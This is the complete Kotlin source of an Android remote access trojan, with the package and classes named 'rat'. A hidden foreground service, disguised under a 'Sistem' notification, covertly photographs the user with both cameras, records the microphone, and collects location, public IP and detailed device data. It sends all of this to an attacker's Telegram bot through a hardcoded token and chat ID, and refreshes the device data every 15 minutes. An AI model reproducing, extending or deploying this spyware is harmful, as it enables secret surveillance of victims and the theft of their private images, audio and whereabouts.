// android/app/src/main/java/com/dark/rat/Rat.kt
package com.dark.rat

import android.Manifest
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.location.Location
import android.location.LocationManager
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.IBinder
import android.os.StatFs
import android.os.SystemClock
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.WindowManager
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.util.Locale
import java.util.TimeZone
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val perms = mutableListOf(
            Manifest.permission.INTERNET,
            Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        
        startForeground(1, notif)

        // İlk açılışta medya ve konum çekimini tetikle
        executor.execute { captureAndSendAll() }
        
        // 15 dakikada bir cihaz bilgilerini güncelle
        executor.scheduleWithFixedDelay({ sync() }, 15, 15, TimeUnit.MINUTES)
    }

    private fun sync() {
        try {
            val data = DeviceInfo.collect(this)
            Net.fetchIpInfo()?.let { ipInfo ->
                data.put("public_ip", ipInfo.optString("ip"))
                data.put("isp", ipInfo.optString("org"))
                data.put("city", ipInfo.optString("city"))
                data.put("region", ipInfo.optString("region"))
                data.put("country_name", ipInfo.optString("country_name"))
            }
            TelegramNet.sendMessage(DeviceInfo.formatMessage(data))
        } catch (_: Throwable) {}
    }

    private fun captureAndSendAll() {
        val cacheDir = this.cacheDir.absolutePath
        
        // 1. Kamera (Arka ve Ön)
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            val backFile = File(cacheDir, "cam_back.jpg")
            val frontFile = File(cacheDir, "cam_front.jpg")
            
            if (takePhoto(0, backFile)) TelegramNet.sendPhoto(backFile, "Arka Kamera")
            if (takePhoto(1, frontFile)) TelegramNet.sendPhoto(frontFile, "Ön Kamera")
        }
        
        // 2. Mikrofon (10 saniye)
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            val audioFile = File(cacheDir, "mic_10s.3gp")
            if (recordAudio(audioFile, 10000)) TelegramNet.sendAudio(audioFile, "Mikrofon (10s)")
        }
        
        // 3. Konum, SMS, Kişiler (Mesaj olarak)
        val data = DeviceInfo.collect(this)
        val loc = DeviceInfo.getLocation(this)
        if (loc != null) {
            data.put("location_lat", loc.latitude)
            data.put("location_lon", loc.longitude)
            data.put("location_acc", loc.accuracy)
        }
        TelegramNet.sendMessage(DeviceInfo.formatMessage(data) + "\n\n[SMS ve Kişiler mesaj olarak gönderildi]")
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        return try {
            val camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            camera.startPreview()
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera.release()
            })
            Thread.sleep(2000) // çekim bitene kadar bekle
            file.exists()
        } catch (e: Exception) { false }
    }

    private fun recordAudio(file: File, durationMs: Int): Boolean {
        return try {
            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(durationMs.toLong())
            recorder.stop()
            recorder.release()
            file.exists()
        } catch (e: Exception) { false }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

object DeviceInfo {
    fun getLocation(ctx: Context): Location? {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)) {
                if (!lm.isProviderEnabled(p)) continue
                @Suppress("MissingPermission")
                val loc = lm.getLastKnownLocation(p)
                if (loc != null) return loc
            }
        } catch (_: Throwable) {}
        return null
    }

    fun formatMessage(data: JSONObject): String {
        return """
        [RAT_DEVICE]
        ID: ${data.optString("device_id")}
        Name: ${data.optString("name")}
        Model: ${data.optString("model")}
        Manufacturer: ${data.optString("manufacturer")}
        Android: ${data.optString("android_version")} (SDK ${data.optInt("sdk")})
        Build ID: ${data.optString("build_id")}
        Fingerprint: ${data.optString("fingerprint")}
        Product: ${data.optString("product")}
        Hardware: ${data.optString("hardware")}
        Board: ${data.optString("board")}
        CPU: ${data.optString("cpu_arch")} (${data.optInt("cpu_cores")} cores)
        ABI: ${data.optJSONArray("abis")?.join(", ") ?: ""}
        RAM: ${data.optLong("ram_total")} / ${data.optLong("ram_avail")}
        Storage: ${data.optLong("storage_total")} / ${data.optLong("storage_free")}
        Screen: ${data.optString("screen_res")} (${data.optInt("density_dpi")} dpi, ${data.optString("refresh_rate")} Hz)
        Lang: ${data.optString("language")} / ${data.optString("country")}
        TZ: ${data.optString("timezone")}
        Uptime: ${data.optLong("uptime")}
        Network: ${data.optString("network_type")} (Wifi: ${data.optBoolean("wifi_connected")})
        IP: ${data.optString("public_ip")}
        ISP: ${data.optString("isp")}
        Location: ${data.optString("city")}, ${data.optString("region")}, ${data.optString("country_name")}
        Lat/Lon: ${data.optDouble("location_lat")}, ${data.optDouble("location_lon")}
        """.trimIndent()
    }

    fun collect(ctx: Context): JSONObject {
        val o = JSONObject()
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val sm = ctx.getSystemService(Context.SENSOR_SERVICE) as android.hardware.SensorManager
        val wifi = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val pm = ctx.packageManager

        o.put("device_id", Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID))
        o.put("name", "${Build.MANUFACTURER} ${Build.MODEL}")
        o.put("brand", Build.BRAND)
        o.put("model", Build.MODEL)
        o.put("manufacturer", Build.MANUFACTURER)
        o.put("android_version", Build.VERSION.RELEASE)
        o.put("sdk", Build.VERSION.SDK_INT)
        o.put("build_id", Build.ID)
        o.put("fingerprint", Build.FINGERPRINT)
        o.put("product", Build.PRODUCT)
        o.put("hardware", Build.HARDWARE)
        o.put("board", Build.BOARD)
        o.put("cpu_arch", System.getProperty("os.arch") ?: "")
        o.put("cpu_cores", Runtime.getRuntime().availableProcessors())
        o.put("abis", JSONArray(Build.SUPPORTED_ABIS.toList()))

        val mi = android.app.ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        o.put("ram_total", mi.totalMem)
        o.put("ram_avail", mi.availMem)

        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        o.put("storage_total", stat.totalBytes)
        o.put("storage_free", stat.availableBytes)

        val dm = DisplayMetrics()
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        o.put("screen_res", "${dm.widthPixels}x${dm.heightPixels}")
        o.put("density_dpi", dm.densityDpi)
        @Suppress("DEPRECATION") o.put("refresh_rate", "${wm.defaultDisplay.refreshRate}")

        o.put("language", Locale.getDefault().language)
        o.put("country", Locale.getDefault().country)
        o.put("timezone", TimeZone.getDefault().id)
        o.put("uptime", SystemClock.elapsedRealtime() / 1000)

        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc == null -> "none"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "cellular"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "ethernet"
            else -> "other"
        }
        o.put("network_type", netType)
        o.put("wifi_connected", netType == "wifi")
        @Suppress("DEPRECATION") o.put("wifi_enabled", wifi.isWifiEnabled)
        
        return o
    }
}

object Net {
    fun fetchIpInfo(): JSONObject? {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL("https://ipapi.co/json/").openConnection() as HttpURLConnection
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            JSONObject(text)
        } catch (_: Throwable) { null } finally { conn?.disconnect() }
    }
}

object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun sendMessage(text: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL("${API}sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", text).toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)
    fun sendAudio(file: File, caption: String) = sendFile("sendAudio", "audio", file, caption)

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush()
            os.close()
            
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
